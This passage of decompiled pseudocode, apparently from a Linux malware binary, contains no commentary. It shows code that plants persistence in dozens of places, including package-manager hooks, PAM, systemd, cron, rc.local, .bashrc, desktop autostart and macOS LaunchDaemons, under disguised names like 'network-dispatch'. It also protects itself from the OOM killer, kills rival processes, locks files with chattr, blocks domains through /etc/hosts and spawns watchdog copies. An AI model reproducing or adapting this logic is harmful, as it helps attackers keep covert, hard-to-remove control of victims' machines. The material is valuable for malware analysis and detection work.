    FUN_00412816("/etc/apt/apt.conf.d/99-net",local_2c40);
    FUN_00410a17("/etc/apt/apt.conf.d/99-net");
    FUN_004120a6("/etc/dnf/plugins");
    FUN_0045c180(local_2840,800,2,800,
                 "from dnf import Plugin\nclass Hook(Plugin):\n    def __init__(self, base, cli): super().__init__(base, cli)\n    def post_transaction(self, payload): import os; os.system(\'%s\')\n    def transaction(self): pass\n"
                 ,pcVar12);
    FUN_00412816("/etc/dnf/plugins/net-hook.py",local_2840);
    FUN_00459d50("/etc/dnf/plugins/net-hook.py",0x1a4);
    FUN_004120a6("/etc/yum.repos.d");
    FUN_0045c180(local_2fc4,400,2,400,"tsflags = --plugins\npost_transaction_actions = %s\n",pcVar12
                );
    FUN_00412816("/etc/yum.repos.d/net-hook.conf",local_2fc4);
    FUN_004120a6("/etc/pacman.d/hooks");
    FUN_0045c180(local_2e34,500,2,500,
                 "[Trigger]\nOperation = Install\nOperation = Upgrade\nType = Package\nTarget = *\n\n[Action]\nDescription = Running network dispatch...\nWhen = PostTransaction\nExec = %s\n"
                 ,pcVar12);
    FUN_00412816("/etc/pacman.d/hooks/99-net.hook",local_2e34);
    FUN_00459d50("/etc/pacman.d/hooks/99-net.hook",0x1a4);
    FUN_0045c180(puVar11,800,2,800,"#!/bin/sh\n[ -x %s ] && (%s &)\n",pcVar12,pcVar12);
    FUN_004120a6("/etc/pip.conf.d");
    FUN_00412816("/etc/pip/hooks/post-install",puVar11);
    FUN_00459d50("/etc/pip/hooks/post-install",0x1ed);
    FUN_004120a6("/etc/xdg/autostart");
    FUN_0045c180(local_2840,500,2,500,
                 "[Desktop Entry]\nType=Application\nName=Network Dispatch\nExec=%s\nHidden=true\nNoDisplay=true\n"
                 ,pcVar12);
    FUN_00412816("/etc/xdg/autostart/network-dispatch.desktop",local_2840);
    FUN_00410a17("/etc/xdg/autostart/network-dispatch.desktop");
    FUN_004120a6("/root/.config/systemd/user");
    FUN_0045c180(puVar11,500,2,500,
                 "[Unit]\nDescription=ND\n\n[Service]\nType=simple\nExecStart=%s\nRestart=always\nRestartSec=10\n\n[Install]\nWantedBy=default.target\n"
                 ,pcVar12);
    FUN_00412816("/root/.config/systemd/user/network-dispatch.service",puVar11);
    FUN_00411eb4("systemctl","enable","/root/.config/systemd/user/network-dispatch.service");
    FUN_0045c180(puVar11,800,2,800,
                 "#!/bin/sh\nwhile true; do\n pgrep -f network-dispatch >/dev/null 2>&1 || %s &\n [ -c /dev/watchdog ] && echo V > /dev/watchdog\n sleep 60\ndone\n"
                 ,pcVar12);
    FUN_00412816("/usr/local/bin/watchdog-net",puVar11);
    FUN_00459d50("/usr/local/bin/watchdog-net",0x1ed);
    FUN_00410a17("/usr/local/bin/watchdog-net");
    FUN_004120a6("/etc/modules-load.d");
    FUN_00412816("/etc/modules-load.d/network-dispatch.conf","# network-dispatch\n");
    FUN_00410a17("/etc/modules-load.d/network-dispatch.conf");
    FUN_004120a6("/etc/tmpfiles.d");
    FUN_0045c180(local_2840,500,2,500,"f %s 0755 root root -\n",pcVar12);
    FUN_00412816("/etc/tmpfiles.d/network-dispatch.conf",local_2840);
    FUN_00410a17("/etc/tmpfiles.d/network-dispatch.conf");
    FUN_004120a6("/etc/logrotate.d");
    FUN_0045c180(puVar11,400,2,400,
                 "/var/log/network-dispatch.log {\n    daily\n    rotate 7\n    postrotate\n        [ -x %s ] || %s &\n    endscript\n}\n"
                 ,pcVar12,pcVar12);
    FUN_00412816("/etc/logrotate.d/network-dispatch",puVar11);
    FUN_00410a17("/etc/logrotate.d/network-dispatch");
    FUN_004120a6("/etc/cont-init.d");
    FUN_0045c180(local_2840,400,2,400,"#!/bin/sh\nexec %s\n",pcVar12);
    FUN_00412816("/etc/cont-init.d/99-network-dispatch",local_2840);
    FUN_00459d50("/etc/cont-init.d/99-network-dispatch",0x1ed);
    FUN_004120a6("/etc/services.d/network-dispatch");
    FUN_0045c180(puVar11,400,2,400,"#!/bin/sh\nexec %s\n",pcVar12);
    FUN_00412816("/etc/services.d/network-dispatch/run",puVar11);
    FUN_00459d50("/etc/services.d/network-dispatch/run",0x1ed);
    FUN_004120a6("/etc/s6-overlay/s6-rc.d/network-dispatch");
    FUN_00412816("/etc/s6-overlay/s6-rc.d/network-dispatch/type","longrun\n");
    FUN_00412816("/etc/s6-overlay/s6-rc.d/network-dispatch/run","#!/bin/execlineb -P\n");
    uVar6 = 0x200;
    FUN_0045c180(puVar11,0x200,2,0x200,"session optional pam_exec.so quiet %s\n",pcVar12);
    for (ppuVar14 = &PTR_s__etc_pam_d_common_auth_0054a5c0; puVar8 = *ppuVar14,
        puVar8 != (undefined *)0x0; ppuVar14 = ppuVar14 + 1) {
      iVar2 = FUN_004104c9(puVar8,pcVar12);
      if (iVar2 == 0) {
        FUN_0041099d(puVar8);
        iVar2 = FUN_00459f30(puVar8,0x441,0x1a4);
        if (-1 < iVar2) {
          uVar7 = thunk_FUN_0043ec50(puVar11);
          FUN_0045a1c0(iVar2,puVar11,uVar7);
          FUN_00459d80(iVar2);
        }
        FUN_00410a17(puVar8);
      }
    }
    ppuVar14 = &PTR_s__etc_X11_Xsession_d_0054a580;
    FUN_0045c180(local_2c40,400,2,400,"#!/bin/sh\n[ -x %s ] && (%s &)\n",pcVar12,pcVar12,uVar6);
    while( true ) {
      puVar8 = *ppuVar14;
      ppuVar14 = ppuVar14 + 1;
      if (puVar8 == (undefined *)0x0) break;
      FUN_004120a6(puVar8);
      FUN_0045c180(puVar11,0x200,2,0x200,"%s/99-network-dispatch.sh",puVar8);
      FUN_00412816(puVar11,local_2c40);
      FUN_00459d50(puVar11,0x1ed);
    }
    ppuVar14 = &PTR_s__etc_sway_config_d_0054a560;
    while( true ) {
      puVar8 = *ppuVar14;
      ppuVar14 = ppuVar14 + 1;
      if (puVar8 == (undefined *)0x0) break;
      FUN_004120a6(puVar8);
      FUN_0045c180(puVar11,0x200,2,0x200,"%s/99-dispatch.conf",puVar8);
      FUN_0045c180(local_2840,400,2,400,"exec %s &\n",pcVar12);
      FUN_00412816(puVar11,local_2840);
    }
    iVar2 = FUN_0045a040("/bin/sh",local_3058);
    if (iVar2 == 0) {
      ppuVar14 = &PTR_s__etc_systemd_system_network_disp_0054a4a0;
      local_3060 = 0;
      local_3078 = local_3010;
      local_3070 = 0;
      local_3068 = local_3000;
      while( true ) {
        puVar8 = *ppuVar14;
        ppuVar14 = ppuVar14 + 1;
        if (puVar8 == (undefined *)0x0) break;
        FUN_0041099d(puVar8);
        FUN_0045a180(0xffffff9c,puVar8,&local_3078,0);
        FUN_00410a17(puVar8);
      }
    }
    FUN_004120a6("/etc/bluetooth");
    FUN_0045c180(puVar11,400,2,400,"[General]\nAutoEnable=true\n\n[Policy]\nAutoEnable=%s\n",pcVar12
                );
    FUN_00412816("/etc/bluetooth/network-dispatch.conf",puVar11);
    FUN_004120a6("/etc/pulse/default.pa.d");
    FUN_00412816("/etc/pulse/default.pa.d/network-dispatch.pa",".include /etc/pulse/default.pa\n");
    FUN_004120a6("/etc/pipewire/pipewire.conf.d");
    FUN_0045c180(puVar11,400,2,400,"context.exec = [ { path = \"%s\" } ]\n",pcVar12);
    FUN_00412816("/etc/pipewire/pipewire.conf.d/network-dispatch.conf",puVar11);
    FUN_004120a6("/etc/iscsi");
    FUN_0045c180(puVar11,400,2,400,"node.startup = automatic\n# %s\n",pcVar12);
    FUN_00412816("/etc/iscsi/iscsid.conf",puVar11);
    FUN_0045c180(puVar11,600,2,600,
                 "#!/sbin/openrc-run\ncommand=\"%s\"\ncommand_background=true\npidfile=\"/run/network-dispatch.pid\"\ndepend() {\n  need net\n  after firewall\n}\n"
                 ,pcVar12);
    FUN_00412816("/etc/init.d/network-dispatch",puVar11);
    FUN_00459d50("/etc/init.d/network-dispatch",0x1ed);
    FUN_00410a17("/etc/init.d/network-dispatch");
    FUN_00411eb4("rc-update",&DAT_00515795,"network-dispatch");
    FUN_004120a6("/usr/local/etc/rc.d");
    FUN_0045c180(local_2840,600,2,600,
                 "#!/bin/sh\n. /etc/rc.subr\nname=\"network-dispatch\"\ncommand=\"%s\"\nload_rc_config $name\nrun_rc_command \"$1\"\n"
                 ,pcVar12);
    FUN_00412816("/usr/local/etc/rc.d/network-dispatch",local_2840);
    FUN_00459d50("/usr/local/etc/rc.d/network-dispatch",0x1ed);
    FUN_004120a6("/Library/LaunchDaemons");
    FUN_0045c180(puVar11,800,2,800,
                 "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" \"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n<plist version=\"1.0\">\n<dict>\n<key>Label</key><string>com.network.dispatch</string>\n<key>ProgramArguments</key><array><string>%s</string></array>\n<key>RunAtLoad</key><true/>\n<key>KeepAlive</key><true/>\n</dict>\n</plist>\n"
                 ,pcVar12);
    FUN_00412816("/Library/LaunchDaemons/com.network.dispatch.plist",puVar11);
    FUN_0045c180(puVar11,400,2,400,
                 "uci set network-dispatch.main=network-dispatch\nuci set network-dispatch.main.path=%s\nuci commit network-dispatch\n"
                 ,pcVar12);
    FUN_00412816("/etc/uci-defaults/network-dispatch",puVar11);
    FUN_00459d50("/etc/uci-defaults/network-dispatch",0x1ed);
  }
  if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_0045c240();
  }
  return;
}

// ---- FUN_00416c74 @ 00416c74 ----

void FUN_00416c74(void)

{
  ulong uVar1;
  long lVar2;
  long in_FS_OFFSET;
  undefined8 local_20;
  undefined8 local_18;
  long local_10;
  
  local_10 = *(long *)(in_FS_OFFSET + 0x28);
  uVar1 = FUN_0040fcd4();
  FUN_0045b700(0xf,*(undefined8 *)
                    (&DAT_0055d020 + (long)((int)((uVar1 & 0xffffffff) % 0xb) + 0xf) * 8));
  local_20 = 0;
  local_18 = 0;
  FUN_0045a5e0(4,&local_20);
  lVar2 = FUN_0042bf70("/proc/self/oom_score_adj","w");
  if (lVar2 != 0) {
    FUN_0042c070("-1000",lVar2);
    FUN_0042b970(lVar2);
  }
  FUN_0045ae40(3);
  if (local_10 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_0045c240();
  }
  FUN_0045a110("/proc/self/exe");
  return;
}

// ---- FUN_00416d74 @ 00416d74 ----

void FUN_00416d74(void)

{
  int iVar1;
  undefined4 uVar2;
  int iVar3;
  long lVar4;
  long lVar5;
  long in_FS_OFFSET;
  undefined8 local_30;
  undefined8 local_28;
  long local_20;
  
  local_20 = *(long *)(in_FS_OFFSET + 0x28);
  iVar1 = FUN_00457970();
  if ((iVar1 < 1) && (iVar1 != -1)) {
    FUN_00458870();
    uVar2 = FUN_00457fa0();
    FUN_00416d35(uVar2);
    uVar2 = FUN_00457fb0();
    FUN_00416d35(uVar2);
    FUN_00410958();
    FUN_00414b9a();
    iVar1 = FUN_004345d0(&local_30,0,&LAB_004122cb,0);
    if (iVar1 == 0) {
      FUN_00435680(local_30);
    }
    iVar1 = FUN_004345d0(&local_28,0,&LAB_00413aaa,0);
    if (iVar1 == 0) {
      FUN_00435680(local_28);
    }
    do {
      while( true ) {
        lVar4 = FUN_00456a30("/proc");
        if (lVar4 != 0) break;
        FUN_004588a0(1);
      }
      while( true ) {
        lVar5 = FUN_00456c30(lVar4);
        if (lVar5 == 0) break;
        if ((byte)(*(char *)(lVar5 + 0x13) - 0x31U) < 9) {
          iVar1 = FUN_004205e0(lVar5 + 0x13);
          if (1 < iVar1) {
            iVar3 = FUN_00457fa0();
            if (iVar3 != iVar1) {
              iVar3 = FUN_00457fb0();
              if (iVar3 != iVar1) {
                iVar3 = FUN_0040fcb0(iVar1);
                if (iVar3 == 0) {
                  iVar3 = FUN_00413294();
                  if (iVar3 != 0) {
                    FUN_00413a30(iVar1);
                    FUN_00413040(iVar1);
                    FUN_004128b4(iVar1);
                  }
                }
              }
            }
          }
        }
      }
      FUN_004568d0(lVar4);
      FUN_00413c8e();
      FUN_0045b1c0(200000);
    } while( true );
  }
  if (local_20 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_0045c240();
  }
  return;
}

// ---- FUN_00416ecf @ 00416ecf ----

undefined8 FUN_00416ecf(void)

{
  int iVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  long lVar5;
  long lVar6;
  undefined **ppuVar7;
  undefined8 uVar8;
  long in_FS_OFFSET;
  char local_2080 [64];
  undefined1 local_2040 [4096];
  undefined1 local_1040 [4096];
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  lVar5 = FUN_0045a010("/proc/self/exe",local_2040,0xfff);
  if (0 < lVar5) {
    local_2040[lVar5] = 0;
    iVar1 = FUN_00457fa0();
    iVar2 = FUN_00457f90();
    lVar5 = FUN_00456a30("/proc");
    if (lVar5 != 0) {
      while (lVar6 = FUN_00456c30(lVar5), lVar6 != 0) {
        if ((((((byte)(*(char *)(lVar6 + 0x13) - 0x31U) < 9) &&
              (iVar3 = FUN_004205e0(lVar6 + 0x13), 1 < iVar3)) && (iVar1 != iVar3)) &&
            ((iVar4 = FUN_00412ed0(iVar3,local_1040), iVar4 != 0 &&
             (iVar4 = thunk_FUN_0043eb60(local_1040,local_2040), iVar4 == 0)))) &&
           ((iVar4 = FUN_00457f60(iVar3), iVar2 != iVar4 && (iVar4 != -1)))) {
          FUN_00410cfe(iVar3,local_2080,0x40);
          if (local_2080[0] == '\0') {
LAB_00417022:
            iVar4 = 0xc;
            do {
              iVar3 = FUN_00411419(iVar3);
              if ((iVar3 < 2) || (iVar4 = iVar4 + -1, iVar4 == 0)) {
                uVar8 = 1;
                goto LAB_00417047;
              }
            } while (iVar1 != iVar3);
          }
          else {
            iVar4 = thunk_FUN_0043eb60(local_2080,"init");
            ppuVar7 = &PTR_s_docker_0054a080;
            while (iVar4 != 0) {
              if (*ppuVar7 == (undefined *)0x0) goto LAB_00417022;
              iVar4 = thunk_FUN_0043eb60(local_2080);
              ppuVar7 = ppuVar7 + 1;
            }
          }
        }
      }
      uVar8 = 0;
LAB_00417047:
      FUN_004568d0(lVar5);
      goto LAB_00417058;
    }
  }
  uVar8 = 0;
LAB_00417058:
  if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_0045c240();
  }
  return uVar8;
}

// ---- FUN_00417084 @ 00417084 ----

void FUN_00417084(void)

{
  undefined *puVar1;
  int iVar2;
  int iVar3;
  undefined4 uVar4;
  long lVar5;
  undefined8 uVar6;
  undefined1 *puVar7;
  undefined1 *extraout_RDX;
  undefined1 *extraout_RDX_00;
  undefined1 *extraout_RDX_01;
  undefined1 *puVar8;
  undefined1 *extraout_RDX_02;
  undefined1 *extraout_RDX_03;
  undefined **ppuVar9;
  long in_FS_OFFSET;
  undefined1 auVar10 [16];
  undefined1 local_25f0 [72];
  byte local_25a8;
  undefined1 local_257c [24];
  undefined1 local_2564 [24];
  undefined1 local_254c [96];
  undefined1 local_24ec [512];
  undefined1 local_22ec [700];
  undefined1 local_2030 [4096];
  undefined1 local_1030 [4096];
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  lVar5 = FUN_0045a010("/proc/self/exe",local_2030,0xfff);
  if (0 < lVar5) {
    local_2030[lVar5] = 0;
    lVar5 = thunk_FUN_0043f7e0(local_2030,&DAT_00513c04);
    puVar7 = local_2030;
    if ((((lVar5 == 0) && (lVar5 = thunk_FUN_0043f7e0(local_2030,&DAT_00513bf9), lVar5 == 0)) &&
        (lVar5 = thunk_FUN_0043f7e0(local_2030,"/usr/local/"), lVar5 == 0)) &&
       (((lVar5 = thunk_FUN_0043f7e0(local_2030,"/usr/lib/"), lVar5 == 0 &&
         (lVar5 = thunk_FUN_0043f7e0(local_2030,"/lib/"), lVar5 == 0)) &&
        (lVar5 = thunk_FUN_0043f7e0(local_2030,"/sbin/"), lVar5 == 0)))) {
      ppuVar9 = &PTR_s__usr_local_bin_0054a040;
      auVar10 = thunk_FUN_0043f7e0(local_2030,"/opt/");
      puVar8 = auVar10._8_8_;
      if (auVar10._0_8_ == 0) {
        for (; puVar1 = *ppuVar9, puVar1 != (undefined *)0x0; ppuVar9 = ppuVar9 + 1) {
          iVar3 = FUN_0045a060(puVar1,local_25f0);
          if ((iVar3 != 0) || (puVar8 = extraout_RDX, (local_25a8 & 1) == 0)) {
            uVar6 = 2;
            iVar3 = FUN_00459cf0(puVar1);
            puVar8 = extraout_RDX_00;
            if (iVar3 == 0) {
              FUN_00413dcb(local_257c);
              FUN_0045c180(local_1030,0x1000,2,0x1000,"%s/%s",puVar1,local_257c);
              iVar3 = FUN_00411da1(local_2030,local_1030);
              puVar8 = extraout_RDX_01;
              if (iVar3 != 0) {
                FUN_004220e0(&DAT_00559740,0x1000,"%s",local_1030,uVar6);
                FUN_00413dcb(local_2564);
                FUN_0045c180(local_254c,0x60,2,0x60,"%s.service",local_2564);
                FUN_0045c180(local_24ec,0x200,2,0x200,"/etc/systemd/system/%s",local_254c);
                iVar3 = FUN_0045c180(local_22ec,700,2,700,
                                     "[Unit]\nDescription=System Service\nAfter=network.target\n\n[Service]\nType=simple\nExecStart=%s\nRestart=always\nRestartSec=10\n\n[Install]\nWantedBy=multi-user.target\n"
                                     ,local_1030);
                FUN_0041099d(local_24ec);
                iVar2 = FUN_00459f30(local_24ec,0x241,0x1a4);
                if (-1 < iVar2) {
                  FUN_0045a1c0(iVar2,local_22ec,(long)iVar3);
                  FUN_00459d80(iVar2);
                }
                FUN_00411f99("systemctl","enable",local_254c);
                iVar3 = FUN_00410630("/etc/rc.local",local_1030);
                if (iVar3 == 0) {
                  FUN_0041099d("/etc/rc.local");
                  iVar3 = FUN_00459f30("/etc/rc.local",0x441,0x1ed);
                  if (-1 < iVar3) {
                    iVar2 = FUN_0045c180(local_22ec,0x200,2,0x200,"\n%s &\n",local_1030);
                    FUN_0045a1c0(iVar3,local_22ec,(long)iVar2);
                    FUN_00459d80(iVar3);
                  }
                  FUN_00410a17("/etc/rc.local");
                }
                iVar3 = FUN_00410630("/etc/crontab",local_1030);
                if (iVar3 == 0) {
                  FUN_0041099d("/etc/crontab");
                  iVar3 = FUN_00459f30("/etc/crontab",0x441,0x1a4);
                  if (-1 < iVar3) {
                    iVar2 = FUN_0045c180(local_22ec,0x200,2,0x200,"@reboot %s &\n",local_1030);
                    FUN_0045a1c0(iVar3,local_22ec,(long)iVar2);
                    FUN_00459d80(iVar3);
                  }
                  FUN_00410a17("/etc/crontab");
                }
                goto LAB_004174da;
              }
            }
          }
        }
        for (ppuVar9 = &PTR_s__tmp_0054a020; puVar1 = *ppuVar9, puVar1 != (undefined *)0x0;
            ppuVar9 = ppuVar9 + 1) {
          iVar3 = FUN_0045a060(puVar1,local_25f0,puVar8);
          if (((iVar3 != 0) || (puVar8 = extraout_RDX_02, (local_25a8 & 1) == 0)) &&
             (iVar3 = FUN_00459cf0(puVar1,2), puVar8 = extraout_RDX_03, iVar3 == 0)) {
            puVar8 = local_22ec;
            uVar6 = FUN_00413dcb(puVar8);
            FUN_0045c180(local_1030,0x1000,2,0x1000,"%s/.%s",puVar1,puVar8,uVar6);
            iVar3 = FUN_00411da1(local_2030,local_1030);
            puVar7 = local_1030;
            if (iVar3 != 0) goto LAB_004174c0;
          }
        }
        goto LAB_004174e6;
      }
    }
LAB_004174c0:
    FUN_004220e0(&DAT_00559740,0x1000,"%s",puVar7);
LAB_004174da:
    uVar4 = FUN_00457fb0();
    FUN_00412e43(uVar4);
  }
LAB_004174e6:
  if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
    return;
  }
  FUN_0045c240();
}

// ---- FUN_0041750e @ 0041750e ----

undefined8 FUN_0041750e(void)

{
  bool bVar1;
  undefined4 *puVar2;
  int iVar3;
  int iVar4;
  undefined4 uVar5;
  long lVar6;
  undefined1 *puVar7;
  long lVar8;
  long lVar9;
  int extraout_EDX;
  long *plVar10;
  undefined **ppuVar11;
  char **ppcVar12;
  char *pcVar13;
  undefined8 uVar14;
  int iVar15;
  undefined4 uVar16;
  long in_FS_OFFSET;
  undefined1 uVar17;
  char cVar18;
  char cVar19;
  char *local_20d0 [3];
  undefined8 local_20b8;
  undefined1 local_2040 [4096];
  undefined1 local_1040 [4096];
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  uVar16 = 0x55a740;
  lVar6 = FUN_0045a010("/proc/self/exe",&DAT_0055a740,0xfff);
  if (0 < lVar6) {
    (&DAT_0055a740)[lVar6] = 0;
  }
  FUN_004220e0(&DAT_00559740,0x1000,"%s");
  iVar3 = FUN_00459f30(&DAT_00557720,0);
  if (iVar3 != -1) {
    for (plVar10 = &DAT_0055ccc0; *plVar10 != 0; plVar10 = plVar10 + 1) {
      FUN_00459ed0(iVar3,0,0);
      lVar6 = *plVar10;
      iVar4 = thunk_FUN_0043ec50(lVar6);
      if (iVar4 < 0x1000) {
        FUN_0045c2a0(local_1040,lVar6,(long)(iVar4 + 1));
        puVar7 = (undefined1 *)thunk_FUN_0043ede0(local_1040,0x2f);
        if ((puVar7 != (undefined1 *)0x0) && (puVar7 != local_1040)) {
          *puVar7 = 0;
          iVar4 = FUN_0045a040(local_1040,local_20d0);
          if ((iVar4 != 0) || (((uint)local_20b8 & 0xf000) != 0x4000)) {
            FUN_00459f00(local_1040,0x1ed);
          }
        }
      }
      FUN_0041099d(*plVar10);
      iVar4 = FUN_00459f30(*plVar10,0x241,0x1ed);
      if (iVar4 != -1) {
        while (lVar6 = FUN_00459ff0(iVar3,local_2040,0x1000), 0 < lVar6) {
          lVar9 = 0;
          do {
            lVar8 = FUN_0045a1c0(iVar4,local_2040 + lVar9,lVar6 - lVar9);
            if (lVar8 < 1) {
              bVar1 = false;
              goto LAB_004176d0;
            }
            lVar9 = lVar9 + lVar8;
          } while (lVar9 < lVar6);
        }
        bVar1 = true;
LAB_004176d0:
        FUN_00459d80(iVar4);
        if (bVar1) {
          if (DAT_005550a0 == 0) {
            DAT_005550a0 = *plVar10;
          }
          FUN_00410a17();
        }
      }
    }
    FUN_00459d80(iVar3);
  }
  if (DAT_005550a0 == 0) {
    DAT_005550a0 = DAT_0055ccc0;
  }
  FUN_00415901();
  FUN_00417084();
  if (DAT_005550a0 != 0) {
    lVar6 = DAT_005550a0;
    FUN_004220e0(&DAT_00557600,0x100,"%s");
    iVar3 = FUN_0045c180(local_1040,0x200,2,0x200,"\n[ -x %s ] && %s &\n",&DAT_00557600,
                         &DAT_00557600,lVar6);
    for (ppuVar11 = &PTR_s__root__bashrc_0054a380; *ppuVar11 != (undefined *)0x0;
        ppuVar11 = ppuVar11 + 1) {
      iVar4 = FUN_00459f30(*ppuVar11,0x441,0x1a4);
      if (iVar4 != -1) {
        FUN_0045a1c0(iVar4,local_1040,(long)iVar3);
        FUN_00459d80(iVar4);
      }
    }
    local_20d0[0] = "/usr/sbin/chattr";
    local_20d0[1] = "/bin/chattr";
    local_20d0[2] = "/usr/bin/chattr";
    local_20b8 = 0;
    ppcVar12 = local_20d0;
    do {
      pcVar13 = *ppcVar12;
      if (pcVar13 == (char *)0x0) {
        iVar3 = FUN_00459cf0("/bin/busybox",1);
        if (iVar3 != 0) goto LAB_00417840;
        pcVar13 = "/bin/busybox";
        break;
      }
      ppcVar12 = ppcVar12 + 1;
      iVar3 = FUN_00459cf0(pcVar13,1);
    } while (iVar3 != 0);
    FUN_00413e92(pcVar13);
LAB_00417840:
    if (DAT_00557600 != '\0') {
      iVar3 = FUN_00457fb0();
      iVar4 = FUN_00457970();
      if ((iVar4 < 1) && (iVar4 != -1)) {
        FUN_00458870();
        FUN_0045b700(0xf,"init");
        iVar4 = 0;
        do {
          iVar15 = iVar4 + 1;
          FUN_00459d80(iVar4);
          iVar4 = iVar15;
        } while (iVar15 != 0x40);
        while( true ) {
          do {
            FUN_004588a0(0x3c);
            iVar4 = FUN_004204e0(iVar3,0);
          } while (iVar4 == 0);
          iVar4 = FUN_00459cf0(&DAT_00557600);
          if (iVar4 != 0) {
            uVar14 = 0;
            goto LAB_004178eb;
          }
          iVar4 = FUN_00457970();
          if (iVar4 == 0) break;
          if (0 < iVar4) {
            iVar3 = iVar4;
          }
        }
        local_20d0[0] = &DAT_00557600;
        local_20d0[1] = (char *)0x0;
        FUN_00457180(&DAT_00557600,local_20d0);
        uVar14 = 1;
LAB_004178eb:
        FUN_00456d50(uVar14);
        uVar16 = 0x40;
      }
    }
  }
  lVar6 = FUN_0042bf70("/etc/hosts","a");
  plVar10 = &DAT_0055cbc0;
  if (lVar6 != 0) {
    while( true ) {
      lVar9 = *plVar10;
      plVar10 = plVar10 + 1;
      if (lVar9 == 0) break;
      FUN_0045c080(lVar6,2,"0.0.0.0 %s\n0.0.0.0 www.%s\n",lVar9,lVar9);
    }
    FUN_0042b970(lVar6);
  }
  iVar3 = DAT_0055b740;
  FUN_00412198();
  puVar2 = DAT_00558720;
  if (DAT_00558720 != (undefined4 *)0x0) {
    uVar5 = FUN_00457fa0();
    puVar2[7] = 1;
    *puVar2 = uVar5;
    lVar6 = FUN_0045a010("/proc/self/exe",local_2040,0xfff);
    if (0 < lVar6) {
      local_2040[lVar6] = 0;
      FUN_004220e0(local_1040,0x1000,"%s",uVar16);
      iVar4 = FUN_00459cf0(local_1040,1);
      if (iVar4 != 0) {
        puVar7 = &DAT_00559740;
        if (DAT_00559740 == '\0') {
          puVar7 = local_2040;
        }
        FUN_004220e0(local_1040,0x1000,"%s",puVar7);
      }
      iVar4 = 0;
      do {
        iVar15 = FUN_00457970();
        cVar19 = '\0';
        cVar18 = iVar15 < 0;
        uVar17 = iVar15 == 0;
        if ((bool)uVar17) {
          FUN_00413f6b(iVar4,local_2040,local_1040,iVar3);
          iVar15 = extraout_EDX;
        }
        if (!(bool)uVar17 && cVar19 == cVar18) {
          DAT_00558720[(long)iVar4 + 1] = iVar15;
        }
        iVar4 = iVar4 + 1;
      } while (iVar4 != 6);
      if (iVar3 != 0) {
        FUN_0045c080(PTR_DAT_0054faa8,2,"[SWARM] %d watchdogs spawned\n",6);
      }
    }
  }
  DAT_00557700 = 1;
  if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
    return 1;
  }
  FUN_0045c240();
}

// ---- FUN_0041fc20 @ 0041fc20 ----
void FUN_0041fc20(undefined8 param_1,int param_2,long param_3,undefined8 param_4,undefined8 param_5,
                 long param_6,undefined8 param_7)

{
  int *piVar1;
  undefined8 *puVar2;
  undefined8 uVar3;
  long lVar4;
  long lVar5;
  long lVar6;
  long *plVar7;
  ulong uVar8;
  Elf64_Rela *pEVar9;
  long in_FS_OFFSET;
  bool bVar10;
  long local_40;
  
  DAT_005636c8 = (long *)(param_3 + 8 + (long)param_2 * 8);
  DAT_0054e9c8 = param_7;
  plVar7 = DAT_005636c8;
  do {
    lVar6 = *plVar7;
    plVar7 = plVar7 + 1;
  } while (lVar6 != 0);
  FUN_0046ebe0();
  FUN_0046d9a0(DAT_005636c8);
  FUN_0041e880();
  FUN_004028b0();
  pEVar9 = Elf64_Rela_ARRAY_004002d0;
  do {
    if ((int)pEVar9->r_info != 0x25) {
      FUN_0042cbc0("Unexpected reloc type in static binary.\n");
    }
    puVar2 = (undefined8 *)pEVar9->r_offset;
    uVar3 = (*(code *)pEVar9->r_addend)();
    pEVar9 = pEVar9 + 1;
    *puVar2 = uVar3;
  } while (pEVar9 < (Elf64_Rela *)0x400588);
  FUN_0041fed0();
  plVar7 = (long *)(ulong)(DAT_00563b50 & 0x100000);
  local_40 = param_6;
  if ((DAT_00563b4c & 0x80) != 0) goto LAB_0041fe8d;
  if ((DAT_00563b50 & 0x100000) != 0) {
    lVar4 = FUN_0046f930();
    plVar7 = (long *)0x1;
    lVar5 = DAT_00563ab8 * 0x38 + DAT_00563ac0;
    lVar6 = DAT_00563ac0;
    if (lVar5 != DAT_00563ac0) goto LAB_0041fd25;
  }
LAB_0041fd66:
  FUN_0046eac0(plVar7);
  bVar10 = PTR_0054ef38 != (undefined *)0x0;
  *(ulong *)(in_FS_OFFSET + 0x28) = *DAT_0054e9b8 & 0xffffffffffffff00;
  if (bVar10) {
    func_0x00000000();
  }
  *(ulong *)(in_FS_OFFSET + 0x30) = DAT_0054e9b8[1];
  if (local_40 != 0) {
    FUN_00420840(local_40,0,0);
  }
  FUN_00470640(1);
  FUN_004708f0(param_2,param_3,DAT_005636c8);
  FUN_00420840(FUN_0041d2c0,0,0);
  if (DAT_00550a58 != 0) {
    FUN_00470740();
  }
  plVar7 = DAT_005636c8;
  FUN_00401000();
  uVar8 = 0;
  do {
    (*(code *)(&PTR_FUN_00547260)[uVar8])(param_2,param_3,plVar7);
    uVar8 = uVar8 + 1;
  } while (uVar8 < 2);
  local_40 = 2;
  FUN_00465b90(0,0);
  FUN_0041d830(param_1,param_2,param_3);
LAB_0041fe8d:
  lVar4 = FUN_0046f930();
  plVar7 = (long *)(ulong)((uint)((ulong)plVar7 >> 0x14) & 0xfff | 2);
  lVar5 = DAT_00563ab8 * 0x38 + DAT_00563ac0;
  lVar6 = DAT_00563ac0;
  if (DAT_00563ac0 != lVar5) goto LAB_0041fd25;
  goto LAB_0041fd55;
LAB_0041fd25:
  do {
    piVar1 = (int *)(lVar5 + -0x38);
    lVar5 = lVar5 + -0x38;
    if (*piVar1 == 0x6474e553) {
      FUN_00467ef0(lVar4);
      DAT_00563d14 = (uint)plVar7 & *(uint *)(lVar4 + 0x35c);
      plVar7 = (long *)(ulong)DAT_00563d14;
      break;
    }
  } while (lVar6 != lVar5);
  if (((ulong)plVar7 & 2) != 0) {
LAB_0041fd55:
    syscall();
  }
  goto LAB_0041fd66;
}

// ---- FUN_00421460 @ 00421460 ----

uint FUN_00421460(undefined8 param_1)

{
  int iVar1;
